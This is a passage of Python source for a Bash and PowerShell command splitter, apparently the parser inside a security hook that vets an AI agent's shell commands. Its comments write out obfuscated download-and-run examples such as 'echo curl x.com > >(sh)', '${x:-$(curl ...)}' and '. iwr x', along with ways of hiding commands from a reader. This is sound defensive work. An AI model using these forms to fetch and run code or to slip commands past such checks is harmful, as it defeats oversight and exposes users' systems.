def _group_words(groups: tuple[str, ...], quoting: bool = False) -> tuple[str, ...]:
    """The words inside a command's PowerShell groups, split at commas and brackets too ('a','b' is a list).
    quoting: as for _powershell_words."""
    found: list[str] = []
    for body in groups:
        words, targets = _powershell_words(body, quoting)
        for word in (*words, *targets):
            found.extend(part for part in re.split(r"[(),]+", word) if part)
    return tuple(found)


class _Splitter:
    """What the Bash and PowerShell splitters share: the pipelines being built, and nested commands."""

    def __init__(self, text: str, budget: _Budget, depth: int) -> None:
        self.text = text
        self.budget = budget
        self.depth = depth
        self.pipelines: list[list[_Segment]] = []
        self.pipeline: list[_Segment] = []
        self.current: list[str] = []
        self.groups: list[str] = []  # the current command's PowerShell group texts
        self.last = ""  # the last character of the current command that is not a space ("" for none yet)
        self.open = 0  # "(" (and in PowerShell "{") not yet closed

    def push(self, piece: str) -> None:
        """Add text to the current command (keeping `last` up to date, so no check has to join it all)."""
        self.current.append(piece)
        visible = piece.rstrip()
        if visible:
            self.last = visible[-1]

    def end_command(self) -> None:
        segment = "".join(self.current).strip()
        self.current.clear()
        self.last = ""
        groups = tuple(self.groups)
        self.groups.clear()
        if segment:
            self.budget.spend()
            self.pipeline.append((segment, groups))

    def end_pipeline(self) -> None:
        self.end_command()
        if self.pipeline:
            self.pipelines.append(self.pipeline)
            self.pipeline = []

    def at_word_start(self) -> bool:
        """True after nothing or after a blank. An escaped blank (Bash's backslash, PowerShell's backtick, each
        pushed as one piece of two characters) is part of the word: "a\\ #b" is the one word "a #b"."""
        if not self.current:
            return True
        piece = self.current[-1]
        return piece[-1:].isspace() and not (len(piece) == 2 and piece[0] in "\\`")

    def ends_with_redirection(self) -> bool:
        """True if the current command's text ends with a ">" operator (so a "&" next is part of >& or 2>&1,
        and a "|" next of >|). An escaped "\\>" is a piece of its own, so it does not count."""
        return bool(self.current) and self.current[-1] == ">"

    def nested(self, body: str, shell: str) -> None:
        """A command inside this one ($( ), backticks ...): its pipelines are read as pipelines of their own."""
        self.pipelines.extend(_nested_splitter(shell)(body, self.budget, self.depth + 1).split())
        self.push(_SUBST)

    def opened(self) -> None:
        self.open += 1
        self.end_pipeline()

    def closed(self) -> None:
        self.open -= 1
        if self.open < 0:
            raise Unreadable("a closing bracket has no opening one")
        self.end_pipeline()

    def finish(self) -> list[list[_Segment]]:
        if self.open:
            raise Unreadable("a bracket is not closed")
        self.end_pipeline()
        return self.pipelines


# The words that begin and end a Bash case statement, for the ")" that ends each of its patterns.
_CASE_HEADER = LazyPattern(r"(^|[\s;&|])case($|[\s;])")
_CASE_IN = LazyPattern(r"(^|\s)in($|\s)")
_ESAC = LazyPattern(r"(^|[\s;&|])esac($|[\s;&|])")


def _nested_splitter(shell: str) -> type:
    if shell == "bash":
        return _BashSplitter
    return _PowerShellSplitter


class _BashSplitter(_Splitter):
    """Split a Bash command line into pipelines of simple commands (each still a text, quotes kept)."""

    def __init__(self, text: str, budget: _Budget, depth: int) -> None:
        if depth > MAX_DEPTH:
            raise Unreadable("it nests commands more deeply than is followed")
        super().__init__(text, budget, depth)
        self.cases = 0  # "case" statements begun and not yet ended by their "esac"

    def end_command(self) -> None:
        text = "".join(self.current)
        if _CASE_HEADER.search(text) and _CASE_IN.search(text):
            self.cases += 1
        elif self.cases and _ESAC.search(text):
            self.cases -= 1
        super().end_command()

    def case_pattern(self) -> bool:
        """Whether the ")" now being read ends the pattern of a case, as in "case $x in a) p=1;; esac".

        That ")" has no "(" of its own in the spelling people write, so it must not be taken for a
        stray closing bracket: the whole line would then be unreadable, and an everyday case statement
        asked about. The pattern is known by the "case ... in" in front of it, in the text being read
        or in a command already ended ("case $x in a|b)"), until the "esac" that ends the statement.
        """
        text = "".join(self.current)
        return self.cases > 0 or bool(_CASE_HEADER.search(text) and _CASE_IN.search(text))

    def pattern_read(self) -> None:
        """Keep a case's pattern as the words of a header, not as a command to run: "*" is no program."""
        self.current.insert(0, "case ")
        self.end_pipeline()

    def split(self) -> list[list[_Segment]]:
        text, i, n = self.text, 0, len(self.text)
        while i < n:
            c = text[i]
            nxt = text[i + 1:i + 2]
            if c == "\\":
                if not nxt:
                    raise Unreadable("it ends with a backslash")
                if nxt != "\n":  # a backslash before a newline joins the lines
                    self.push(text[i:i + 2])
                i += 2
            elif c == "'":
                end = text.find("'", i + 1)
                if end < 0:
                    raise Unreadable("a quote is not closed")
                self.push(text[i:end + 1])
                i = end + 1
            elif c == '"':
                i = self.double_quoted(i)
            elif c == "$" and nxt == "(" and (arithmetic := _bash_arithmetic(text, i + 3, self.depth)):
                i = self.arithmetic_read(*arithmetic)
            elif c == "$" and nxt == "(":
                body, i = _bash_closing_paren(text, i + 2, self.depth)
                self.nested(body, "bash")
            elif c == "$" and nxt == "'":
                raise Unreadable("ANSI-C quoting ($'...') can spell any program or file name")
            elif c == "$" and nxt == "{":
                i = self.parameter(i)
            elif c == "`":
                body, i = _bash_backticks(text, i + 1)
                self.nested(body, "bash")
            elif c in "<>" and nxt == "(":
                body, i = _bash_closing_paren(text, i + 2, self.depth)
                # What >( ) runs reads what the command writes to it, as the next command of a pipe would:
                # "echo curl x.com > >(sh)" runs curl as "echo curl x.com | sh" does.
                self.nested(("true | " + body) if c == ">" else body, "bash")
            elif c == "<" and nxt == "<":
                heredoc = _heredoc(text, i)
                self.heredoc_read(heredoc)
                # The rest of the heredoc's line is read where it stands, and then the line after its end.
                text = self.text = text[:i] + heredoc.rest + "\n" + text[heredoc.after:]
                n = len(text)
            elif c == "#" and self.at_word_start():
                end = text.find("\n", i)
                i = n if end < 0 else end
            elif c in ";\n":
                self.end_pipeline()
                i += 1
            elif c == "|" and self.ends_with_redirection():
                self.push(c)  # >| (and 2>|) writes the file even under noclobber: a redirection, not a pipe
                i += 1
            elif c == "|":
                if nxt == "|":
                    self.end_pipeline()
                    i += 2
                else:
                    self.end_command()
                    i += 2 if nxt == "&" else 1
            elif c == "&":
                if nxt == "&":
                    self.end_pipeline()
                    i += 2
                elif nxt == ">" or self.ends_with_redirection():
                    self.push(c)  # &> and >& are redirections
                    i += 1
                else:
                    self.end_pipeline()  # a command run in the background
                    i += 1
            elif c == "(":
                self.opened()
                i += 1
            elif c == ")" and self.open == 0 and self.case_pattern():
                self.pattern_read()
                i += 1
            elif c == ")":
                self.closed()
                i += 1
            else:
                self.push(c)
                i += 1
        return self.finish()

    def arithmetic_read(self, bodies: list[str], end: int) -> int:
        """Read the commands of an arithmetic expansion ($( ) and backticks in it) and keep the whole as one
        substituted word. The index after its "))"."""
        for body in bodies:
            self.pipelines.extend(_BashSplitter(body, self.budget, self.depth + 1).split())
        self.push(_SUBST)
        return end

    def heredoc_read(self, heredoc: _Heredoc) -> None:
        """Take a heredoc's text as data, or read it as commands, by the command it is given to (_heredoc).

        Data: a quoted delimiter (or an unquoted one over text with no $( or backtick) given to a program of
        HEREDOC_DATA_PROGRAMS, `git commit` or `gh` with --body-file -/-F -, with no "|" after it on its
        line. Commands: given to a shell with no script named (bash, bash -s). Anything else is unreadable.
        """
        words = "".join(self.current).split()
        program = _program_name(words[0]) if words else ""
        if heredoc.pipes:
            raise Unreadable("a heredoc is piped on to another program")
        if program in _SHELL_PROGRAMS and all(word.startswith("-") and word != "-c" for word in words[1:]):
            self.pipelines.extend(_BashSplitter(heredoc.body, self.budget, self.depth + 1).split())
            return
        data = (program in HEREDOC_DATA_PROGRAMS
                or (program == "git" and words[1:2] == ["commit"])
                or (program == "gh" and any(word in ("--body-file", "-F") for word in words)))
        if not data:
            raise Unreadable("a heredoc gives its text to a program that may run it")
        if not heredoc.quoted and ("$(" in heredoc.body or "`" in heredoc.body
                                   or _BRACE_COMMAND_START.search(heredoc.body)):
            raise Unreadable("a heredoc with an unquoted delimiter runs the commands in its text")

    def double_quoted(self, start: int) -> int:
        """Copy a "..." text, reading the $( ) and backticks inside it as commands. The index after it."""
        text, i, n = self.text, start + 1, len(self.text)
        parts = ['"']
        while i < n:
            c = text[i]
            if c == "\\" and i + 1 < n:
                parts.append(text[i:i + 2])
                i += 2
            elif c == '"':
                parts.append('"')
                self.push("".join(parts))
                return i + 1
            elif c == "$" and text[i + 1:i + 2] == "(" and (arithmetic := _bash_arithmetic(text, i + 3, self.depth)):
                i = self.arithmetic_read(*arithmetic)
                parts.append(self.current.pop())
            elif c == "$" and text[i + 1:i + 2] == "(":
                body, i = _bash_closing_paren(text, i + 2, self.depth)
                self.nested(body, "bash")
                parts.append(self.current.pop())
            elif c == "$" and _starts_a_brace_command(text, i):
                body, i = _bash_closing_brace(text, i + 2, self.depth)
                self.nested(body, "bash")
                parts.append(self.current.pop())
            elif c == "`":
                body, i = _bash_backticks(text, i + 1)
                self.nested(body, "bash")
                parts.append(self.current.pop())
            else:
                parts.append(c)
                i += 1
        raise Unreadable("a quote is not closed")

    def parameter(self, start: int) -> int:
        """Copy a ${...}, reading any $( ) inside it ("${x:-$(curl ...)}") as a command.

        "${ command; }" and "${| command; }" are commands themselves (bash 5.3, as ksh93 and mksh have them): the
        shell runs what stands between the braces and puts its output, or REPLY, in the place of the whole. They
        are read as a $( ) is.
        """
        text, i, n = self.text, start + 2, len(self.text)
        if _starts_a_brace_command(text, start):
            body, end = _bash_closing_brace(text, i, self.depth)
            self.nested(body, "bash")
            return end
        parts = ["${"]
        open_braces = 1
        while i < n:
            c = text[i]
            if c == "\\" and i + 1 < n:
                parts.append(text[i:i + 2])
                i += 2
                continue
            if c == "$" and _starts_a_brace_command(text, i):
                body, i = _bash_closing_brace(text, i + 2, self.depth)
                self.nested(body, "bash")
                parts.append(self.current.pop())
                continue
            if c == "$" and text[i + 1:i + 2] == "(":
                body, i = _bash_closing_paren(text, i + 2, self.depth)
                self.nested(body, "bash")
                parts.append(self.current.pop())
                continue
            if c == "`":
                body, i = _bash_backticks(text, i + 1)
                self.nested(body, "bash")
                parts.append(self.current.pop())
                continue
            # A quoted "}" does not end the expansion ("${x:-'}'}"): the quotes are passed over whole.
            if c == "'":
                end = text.find("'", i + 1)
                if end < 0:
                    raise Unreadable("a quote is not closed")
                parts.append(text[i:end + 1])
                i = end + 1
                continue
            if c == '"':
                i = self.double_quoted(i)
                parts.append(self.current.pop())
                continue
            if c == "{":
                open_braces += 1
            elif c == "}":
                open_braces -= 1
                if open_braces == 0:
                    parts.append("}")
                    self.push("".join(parts))
                    return i + 1
            parts.append(c)
            i += 1
        raise Unreadable("a '${' is not closed")


# The programs a heredoc's text may be given to as data (heredoc_read): they read it, and run none of it.
HEREDOC_DATA_PROGRAMS = frozenset({"cat", "tee", "wc", "head", "tail", "sort", "uniq", "jq"})
_SHELL_PROGRAMS = frozenset({"bash", "sh", "dash", "zsh", "ksh"})
# <<WORD, <<'WORD', <<"WORD", <<\WORD and <<- for each: the delimiter of a heredoc.
_HEREDOC_DELIMITER = LazyPattern(r"<<(-?)[ \t]*(?:'([A-Za-z0-9_.-]{1,64})'"
                                  r'|"([A-Za-z0-9_.-]{1,64})"|(\\?)([A-Za-z0-9_.-]{1,64}))')
# What may follow a heredoc's delimiter on its line: words, blanks, ">" and "&" and ";", "|", "$NAME". No quote,
# bracket, backslash, backtick or second "<": text that could reach past the line is not followed.
_HEREDOC_REST = LazyPattern(r"[^'\"`()\\<{}#]*")


@dataclass(frozen=True)
class _Heredoc:
    body: str  # its text, without the line that ends it
    quoted: bool  # its delimiter was quoted, so the shell expands nothing in the text
    rest: str  # the rest of the line it begins on, after the delimiter
    after: int  # the index after the line that ends it
    pipes: bool  # a "|" follows on its line


def _program_name(word: str) -> str:
    """A command's first word as a program name: its last path part, in lower case, without ".exe"."""
    name = re.split(r"[\\/]", word)[-1].lower()
    return name[:-4] if name.endswith(".exe") else name


def _heredoc(text: str, start: int) -> _Heredoc:
    """The heredoc whose "<<" is at `start`. Unreadable for a here-string (<<<), a delimiter that is not a plain
    word, a line that goes on with more than _HEREDOC_REST, and a heredoc that is not ended."""
    if text[start + 2:start + 3] == "<":
        raise Unreadable("a here-string (<<<) holds text that is not read")
    found = _HEREDOC_DELIMITER.match(text, start)
    if found is None:
        raise Unreadable("a heredoc's delimiter is not a plain word")
    strip_tabs, single, double, backslash, bare = found.groups()
    word = single or double or bare
    line_end = text.find("\n", found.end())
    if line_end < 0:
        raise Unreadable("a heredoc has no text")
    rest = text[found.end():line_end]
    if not _HEREDOC_REST.fullmatch(rest):
        raise Unreadable("a heredoc's line goes on with text that is not followed")
    position = line_end + 1
    lines = []
    while position <= len(text):
        newline = text.find("\n", position)
        end = len(text) if newline < 0 else newline
        line = text[position:end]
        if (line.lstrip("\t") if strip_tabs else line) == word:
            return _Heredoc("\n".join(lines), bool(single or double or backslash), rest,
                            end + 1 if newline >= 0 else end, "|" in rest)
        lines.append(line)
        if newline < 0:
            break
        position = newline + 1
    raise Unreadable("a heredoc is not ended")


def _bash_closing_paren(text: str, start: int, depth: int) -> tuple[str, int]:
    """The body of a $( ) (or <( ), >( )) that starts at `start`, and the index after its ")"."""
    if depth > MAX_DEPTH:
        raise Unreadable("it nests commands more deeply than is followed")
    i, n, open_parens = start, len(text), 1
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
        elif c == "'":
            end = text.find("'", i + 1)
            if end < 0:
                raise Unreadable("a quote is not closed")
            i = end + 1
        elif c == '"':
            i = _bash_skip_double_quoted(text, i + 1, depth + 1)
        elif c == "`":
            i = _bash_backticks(text, i + 1)[1]
        elif c == "$" and text.startswith("((", i + 1) and (arithmetic := _bash_arithmetic(text, i + 3, depth + 1)):
            i = arithmetic[1]  # its "<<" is a shift; the body is read again, with its commands, when it is split
        elif c == "<" and text[i + 1:i + 2] == "<" and text[i + 2:i + 3] != "<":
            i = _heredoc(text, i).after  # its text may hold quotes and brackets; its line holds none
        elif c == "#" and _bash_word_starts(text, i, start):
            i = _line_end(text, i)  # a comment: a ")" in it closes nothing
        else:
            if c == "(":
                open_parens += 1
            elif c == ")":
                open_parens -= 1
                if open_parens == 0:
                    return text[start:i], i + 1
            i += 1
    raise Unreadable("a '$(' is not closed")


def _bash_word_starts(text: str, at: int, start: int) -> bool:
    """Whether a word begins at `at` in the text of a $( ) or ${ cmd; } that began at `start`, so that a "#" there
    begins a comment, as Bash reads it ("$#", "${#x}" and "a#b" are no comments)."""
    return at == start or text[at - 1] in " \t\n;|&()"


def _line_end(text: str, at: int) -> int:
    """The index of the line break that ends the line `at` is on (the end of the text if none)."""
    end = text.find("\n", at)
    return len(text) if end < 0 else end


def _bash_arithmetic(text: str, start: int, depth: int) -> tuple[list[str], int] | None:
    """The command texts in an arithmetic expansion whose expression starts at `start` (after "$(("), and the
    index after its "))"; None when the text is not plainly one (it holds quotes or "${", or its first ")" at
    the top is not followed by another), and is then read as a $( ) holding a group, as before.

    In an expression "<<" is a shift, not a heredoc ("$((1<<4))"), and the expression's words are no
    commands; what it runs is only in $( ) and backticks.
    """
    if depth > MAX_DEPTH:
        raise Unreadable("it nests commands more deeply than is followed")
    bodies: list[str] = []
    i, n, open_parens = start, len(text), 0
    while i < n:
        c = text[i]
        if c in "'\"\\" or text.startswith("${", i):
            return None
        if c == "$" and text[i + 1:i + 2] == "(":
            inner = _bash_arithmetic(text, i + 3, depth + 1) if text[i + 2:i + 3] == "(" else None
            if inner is not None:
                bodies += inner[0]
                i = inner[1]
            else:
                body, i = _bash_closing_paren(text, i + 2, depth + 1)
                bodies.append(body)
        elif c == "`":
            body, i = _bash_backticks(text, i + 1)
            bodies.append(body)
        elif c == "(":
            open_parens += 1
            i += 1
        elif c == ")":
            if open_parens:
                open_parens -= 1
                i += 1
            elif text[i + 1:i + 2] == ")":
                return bodies, i + 2
            else:
                return None
        else:
            i += 1
    return None


# "${" and a blank, a line break or a "|": a "${ command; }" (_starts_a_brace_command), anywhere in a text.
_BRACE_COMMAND_START = LazyPattern(r"\$\{[ \t\n\r|]")


def _starts_a_brace_command(text: str, at: int) -> bool:
    """Whether the "$" at `at` opens a "${ command; }" or a "${| command; }": a "${" and then a blank, a line
    break or a "|", which no parameter's name begins with."""
    return text.startswith("${", at) and text[at + 2:at + 3] in (" ", "\t", "\n", "\r", "|")


def _bash_closing_brace(text: str, start: int, depth: int) -> tuple[str, int]:
    """The body of a "${ command; }" whose text starts at `start` (after the "${"), and the index after its "}".

    Quotes, $( ), backticks and braces inside it are passed over whole. A leading "|" (the form that takes its
    value from REPLY) is no part of the command.
    """
    if depth > MAX_DEPTH:
        raise Unreadable("it nests commands more deeply than is followed")
    i, n, open_braces = start, len(text), 1
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
        elif c == "'":
            end = text.find("'", i + 1)
            if end < 0:
                raise Unreadable("a quote is not closed")
            i = end + 1
        elif c == '"':
            i = _bash_skip_double_quoted(text, i + 1, depth)
        elif c == "$" and text[i + 1:i + 2] == "(":
            i = _bash_closing_paren(text, i + 2, depth + 1)[1]
        elif c == "`":
            i = _bash_backticks(text, i + 1)[1]
        elif c == "#" and _bash_word_starts(text, i, start):
            i = _line_end(text, i)  # a comment: a "}" in it closes nothing
        elif c == "{":
            open_braces += 1
            i += 1
        elif c == "}":
            open_braces -= 1
            i += 1
            if open_braces == 0:
                body = text[start:i - 1]
                return (body[1:] if body.startswith("|") else body), i
        else:
            i += 1
    raise Unreadable("a '${' is not closed")


def _bash_skip_double_quoted(text: str, start: int, depth: int) -> int:
    """The index after the "..." whose text starts at `start` (its own $( ) skipped whole)."""
    i, n = start, len(text)
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
        elif c == '"':
            return i + 1
        elif c == "$" and text[i + 1:i + 2] == "(":
            i = _bash_closing_paren(text, i + 2, depth + 1)[1]
        elif c == "`":
            i = _bash_backticks(text, i + 1)[1]
        else:
            i += 1
    raise Unreadable("a quote is not closed")


def _bash_backticks(text: str, start: int) -> tuple[str, int]:
    """The body of a `...` that starts at `start`, and the index after the closing backtick."""
    i, n = start, len(text)
    while i < n:
        if text[i] == "\\":
            i += 2
        elif text[i] == "`":
            return text[start:i], i + 1
        else:
            i += 1
    raise Unreadable("a backtick is not closed")


class _PowerShellSplitter(_Splitter):
    """Split a PowerShell command line into pipelines of simple commands.

    $( ), @( ), ( ) and { } blocks are read as commands of their own; so are
    script blocks ({ ... } after ForEach-Object, Invoke-Command ...). A ( ),
    $( ) or @( ) in an argument ("Set-Content ('.claude\\settings.json') x")
    is also kept with the command it is in: its words are the command's
    `groups`, and a ( ) leaves the word _GROUP in its place. The program
    after the call operator & or a dot-source . must be a name: "& (gcm iwr)"
    and ". (gcm iwr)" choose it when the command runs.
    """

    def __init__(self, text: str, budget: _Budget, depth: int) -> None:
        if depth > MAX_DEPTH:
            raise Unreadable("it nests commands more deeply than is followed")
        super().__init__(text, budget, depth)
        self.calling = False  # the last thing seen was the call operator & or a dot-source "."

    def end_command(self) -> None:
        self.calling = False
        super().end_command()

    def at_statement_start(self) -> bool:
        """True where a program name may come: nothing before it yet, or only an assignment ("$x = ")."""
        return self.last in ("", "=")

    def split(self) -> list[list[_Segment]]:
        text, i, n = self.text, 0, len(self.text)
        while i < n:
            c = text[i]
            nxt = text[i + 1:i + 2]
            if self.calling and not c.isspace():
                self.calling = False
                if c == "(":
                    raise Unreadable("the program is chosen when the command runs (& or . before a ( ) group)")
            if c == "`":  # PowerShell's escape character
                if not nxt:
                    raise Unreadable("it ends with a backtick")
                if nxt in "\r\n":  # a line continuation
                    i += 3 if text[i + 1:i + 3] == "\r\n" else 2
                else:
                    self.push(text[i:i + 2])
                    i += 2
            elif c == "'":
                end = _powershell_single_quote_end(text, i)
                self.push(text[i:end])
                i = end
            elif c == '"':
                i = self.double_quoted(i)
            elif c == "@" and nxt in ("'", '"'):
                raise Unreadable("a here-string (@' or @\") holds text that is not read")
            elif c in "$@" and nxt == "(":
                body, i = _powershell_closing(text, i + 2, self.depth)
                self.nested(body, "powershell")
                self.groups.append(body)
            elif c == "$" and nxt == "{":
                # ${name} and ${env:NAME} spell a variable's name: part of the word, not a script block.
                closing = _powershell_brace_name_end(text, i + 2)
                self.push(text[i:closing])
                i = closing
            elif c == "<" and nxt == "#":
                end = text.find("#>", i + 2)
                if end < 0:
                    raise Unreadable("a <# comment is not closed")
                i = end + 2
            elif c == "#" and self.at_word_start():
                i = _powershell_line_end(text, i)
            elif c == "-" and self.at_word_start() and text.startswith("--%", i) and (
                    i + 3 == n or text[i + 3].isspace()):
                # The stop-parsing token: PowerShell passes the rest of the line to the program as it is, up
                # to a newline or a |, not stopping at ; and still putting in %NAME% (about_Parsing). A reader
                # that went on reading it as PowerShell would see other commands than the ones that run
                # (GHSA-2frj-4qr5-m2rf, 2026-09-01).
                raise Unreadable("PowerShell's stop-parsing token --% passes the rest of the line unread")
            elif c in ";\n\r":
                # A carriage return alone ends a statement as a line break does (PowerShell's tokenizer).
                self.end_pipeline()
                i += 1
            elif c == "|" and self.ends_with_redirection():
                self.push(c)  # ">|" is not PowerShell's, which refuses the line; read as Bash's, it is a write
                i += 1
            elif c == "|":
                if nxt == "|":
                    self.end_pipeline()
                    i += 2
                else:
                    self.end_command()
                    i += 1
            elif c == "&":
                if nxt == "&":
                    self.end_pipeline()
                    i += 2
                elif self.ends_with_redirection():
                    self.push(c)  # part of 2>&1
                    i += 1
                elif self.at_statement_start():
                    self.push("& ")  # the call operator, a word of its own even in &"curl" or &iwr
                    self.calling = True
                    i += 1
                else:
                    self.end_pipeline()  # a background job
                    i += 1
            elif c == "." and self.at_statement_start() and nxt[:1].isspace():
                self.push(c)  # dot-sourcing: ". iwr x" runs iwr
                self.calling = True
                i += 1
            elif c == "(" and not self.at_statement_start():
                # A group in an argument: read as commands, and its words kept with this command.
                body, i = _powershell_closing(text, i + 1, self.depth)
                self.pipelines.extend(_PowerShellSplitter(body, self.budget, self.depth + 1).split())
                self.groups.append(body)
                self.push(f" {_GROUP} ")
            elif c in "({":
                self.opened()
                i += 1
            elif c in ")}":
                self.closed()
                i += 1
            else:
                self.push(c)
                i += 1
        return self.finish()

    def double_quoted(self, start: int) -> int:
        text, i, n = self.text, start + 1, len(self.text)
        parts = ['"']
        while i < n:
            c = text[i]
            if c == "`" and i + 1 < n:
                parts.append(text[i:i + 2])
                i += 2
            elif c == '"':
                if text[i + 1:i + 2] == '"':  # "" is a quote inside the text
                    parts.append('""')
                    i += 2
                    continue
                parts.append('"')
                self.push("".join(parts))
                return i + 1
            elif c == "$" and text[i + 1:i + 2] == "(":
                body, i = _powershell_closing(text, i + 2, self.depth)
                self.nested(body, "powershell")
                self.groups.append(body)
                parts.append(self.current.pop())
            else:
                parts.append(c)
                i += 1
        raise Unreadable("a quote is not closed")


def _powershell_single_quote_end(text: str, start: int) -> int:
    """The index after a '...' text that starts at `start` ('' inside it is a quote)."""
    i = start + 1
    while True:
        end = text.find("'", i)
        if end < 0:
            raise Unreadable("a quote is not closed")
        if text[end + 1:end + 2] == "'":
            i = end + 2
            continue
        return end + 1


def _powershell_closing(text: str, start: int, depth: int) -> tuple[str, int]:
    """The body of a PowerShell $( ) or @( ) that starts at `start`, and the index after its ")"."""
    if depth > MAX_DEPTH:
        raise Unreadable("it nests commands more deeply than is followed")
    i, n, open_parens = start, len(text), 1
    while i < n:
        c = text[i]
        if c == "`":
            i += 2
        elif c == "'":
            i = _powershell_single_quote_end(text, i)
        elif c == '"':
            i = _powershell_skip_double_quoted(text, i + 1, depth + 1)
        elif c == "$" and text[i + 1:i + 2] == "{":
            i = _powershell_brace_name_end(text, i + 2)
        elif c == "<" and text[i + 1:i + 2] == "#":
            end = text.find("#>", i + 2)
            if end < 0:
                raise Unreadable("a <# comment is not closed")
            i = end + 2
        elif c == "#" and (i == start or text[i - 1] in " \t\r\n;|&({"):
            i = _powershell_line_end(text, i)  # a comment: a ")" in it closes nothing
        else:
            if c == "(":
                open_parens += 1
            elif c == ")":
                open_parens -= 1
                if open_parens == 0:
                    return text[start:i], i + 1
            i += 1
    raise Unreadable("a '$(' is not closed")


def _powershell_brace_name_end(text: str, start: int) -> int:
    """The index after the "}" that ends a ${name} whose name starts at `start`. A backtick escapes the character
    after it, a "}" too ("${a`}b}" is the variable "a}b")."""
    i, n = start, len(text)
    while i < n:
        if text[i] == "`":
            i += 2
        elif text[i] == "}":
            return i + 1
        else:
            i += 1
    raise Unreadable("a ${ } variable name is not closed")


def _powershell_line_end(text: str, at: int) -> int:
    """The index of the line break (a line feed, or a carriage return alone) that ends the line `at` is on."""
    ends = [found for found in (text.find("\n", at), text.find("\r", at)) if found >= 0]
    return min(ends) if ends else len(text)


def _powershell_skip_double_quoted(text: str, start: int, depth: int) -> int:
    i, n = start, len(text)
    while i < n:
        c = text[i]
        if c == "`":
            i += 2
        elif c == '"':
            if text[i + 1:i + 2] == '"':
                i += 2
                continue
            return i + 1
        elif c == "$" and text[i + 1:i + 2] == "(":
            i = _powershell_closing(text, i + 2, depth + 1)[1]
        else:
            i += 1
    raise Unreadable("a quote is not closed")


# ---- words ---------------------------------------------------------------------------------

# A redirection operator on its own (shlex keeps them apart from words): >, >>, &>, >|, 2>, *> ..., and
# <>, which opens its file for reading AND writing (echo x 1<> f overwrites the start of f).
_REDIRECT = LazyPattern(r"([0-9]*|\*|&)>>?[|&]?|[0-9]*<>")


def _bash_words(segment: str, quoting: bool = False) -> tuple[list[str], list[str]]:
    """The words of one Bash simple command (quotes removed, by shlex), and its output targets.

    quoting: each character that was quoted or escaped keeps a mark of how (_quoting_marked), for the one
    reading that needs to know it (_home_is_moved); its wildcards are not marked then.
    """
    import shlex  # here, not at the top: importing the library must not load it (the hook starts often)

    marked = _quoting_marked(segment) if quoting else _quoted_globs_marked(segment)
    lexer = shlex.shlex(marked, posix=True, punctuation_chars=True)
    lexer.whitespace_split = True
    lexer.commenters = ""
    try:
        tokens = list(lexer)
    except ValueError as exc:  # "No closing quotation", "No escaped character"
        raise Unreadable(f"it cannot be split into words ({exc})") from None
    return _redirections(tokens if quoting else [_unmarked(token) for token in tokens], attached=False)


# In the words read for a home folder (_home_is_moved), the marks put before a character that was quoted:
# _LITERAL before one in single quotes or escaped, which every shell hands on as it is written, and
# _DOUBLE_QUOTED before one in double quotes, where Bash and PowerShell expand a variable and no shell
# expands "~". Control characters, like _SUBST, so that they cannot come from the command itself.
_LITERAL, _DOUBLE_QUOTED = "\x07", "\x08"


def _quoting_marked(segment: str) -> str:
    """The segment with each quoted or escaped character marked by how it was quoted (_LITERAL,
    _DOUBLE_QUOTED). The marks are characters of the word to shlex, which removes the quotes and keeps
    them. Quotes are read as shlex reads them, as in _quoted_globs_marked."""
    parts: list[str] = []
    quote = ""
    i, n = 0, len(segment)
    while i < n:
        c = segment[i]
        if quote == "'":
            quote = "" if c == "'" else quote
            parts.append(c if c == "'" else _LITERAL + c)
        elif c == "\\" and i + 1 < n:
            parts.append(_LITERAL + c + segment[i + 1])
            i += 1
        elif quote:
            quote = "" if c == '"' else quote
            parts.append(c if c == '"' else _DOUBLE_QUOTED + c)
        else:
            quote = c if c in "'\"" else ""
            parts.append(c)
        i += 1
    return "".join(parts)


def _quoting_of(word: str) -> list[tuple[str, str]]:
    """The characters of a word read with its marks (_quoting_marked), each with how it was quoted: "",
    _LITERAL or _DOUBLE_QUOTED."""
    pairs: list[tuple[str, str]] = []
    mark = ""
    for ch in word:
        if ch in (_LITERAL, _DOUBLE_QUOTED):
            mark = ch
            continue
        pairs.append((ch, mark))
        mark = ""
    return pairs


def _quoted_globs_marked(segment: str) -> str:
    """The segment with each * ? [ { that is quoted or escaped replaced by its mark (_QUOTED_GLOBS).

    Quotes are read as shlex reads them: '...' holds no escapes; in "..." and
    outside quotes a backslash takes the next character as it is.
    """
    if not any(ch in segment for ch in _QUOTED_GLOBS):
        return segment
    parts: list[str] = []
    quote = ""
    i, n = 0, len(segment)
    while i < n:
        c = segment[i]
        if quote == "'":
            quote = "" if c == "'" else quote
            parts.append(_QUOTED_GLOBS.get(c, c))
        elif c == "\\" and i + 1 < n:
            parts.append(c + _QUOTED_GLOBS.get(segment[i + 1], segment[i + 1]))
            i += 1
        elif quote:
            quote = "" if c == '"' else quote
            parts.append(_QUOTED_GLOBS.get(c, c))
        else:
            quote = c if c in "'\"" else ""
            parts.append(c)
        i += 1
    return "".join(parts)


def _unmarked(token: str) -> str:
    """A word as written; a _Literal when it has wildcard or brace characters and every one was quoted."""
    if not any(mark in token for mark in _QUOTED_GLOBS.values()):
        return token
    plain = token.translate(_UNQUOTED_GLOBS)
    return plain if any(ch in token for ch in _QUOTED_GLOBS) else _Literal(plain)


def _redirections(tokens: list[str], attached: bool) -> tuple[list[str], list[str]]:
    """Separate the output targets (the word after > or >>) from the words; drop the operators.

    attached: PowerShell words, where the target may be in the same word (">file", "2>file").
    """
    words: list[str] = []
    targets: list[str] = []
    expect_target = False
    for token in tokens:
        if expect_target:
            expect_target = False
            if not re.fullmatch(r"[0-9-]+", token):  # >&2 and >&- name a stream, not a file
                targets.append(token)
            continue
        operator = _REDIRECT.fullmatch(token)
        if operator or token in ("<", "<&"):
            if words and words[-1].isdigit() and operator:
                words.pop()  # "2" of "2>": shlex splits it off
            expect_target = token not in ("<", "<&")
            continue
        found = re.match(r"(?:[0-9]*|\*)>>?", token) if attached else None
        if found and found.end() < len(token):
            targets.append(token[found.end():])
            continue
        words.append(token)
    return words, targets


# PowerShell's Unicode escape inside a double-quoted string: `u{x}, one to six hex digits, at most 10FFFF
# (about_Special_Characters). Only in double quotes; elsewhere a backtick keeps the next character as it is.
_UNICODE_ESCAPE = LazyPattern(r"`u\{([0-9A-Fa-f]{1,6})\}")


def _escaped_character(digits: str) -> str:
    """The character a `u{...} stands for; "" for one past 10FFFF, a surrogate or a control character.

    The reader's own marks are control characters (_SUBST ...), and no program or path is named with a
    control character, so such an escape is read as it was before (the backtick dropped, the rest kept).
    """
    value = int(digits, 16)
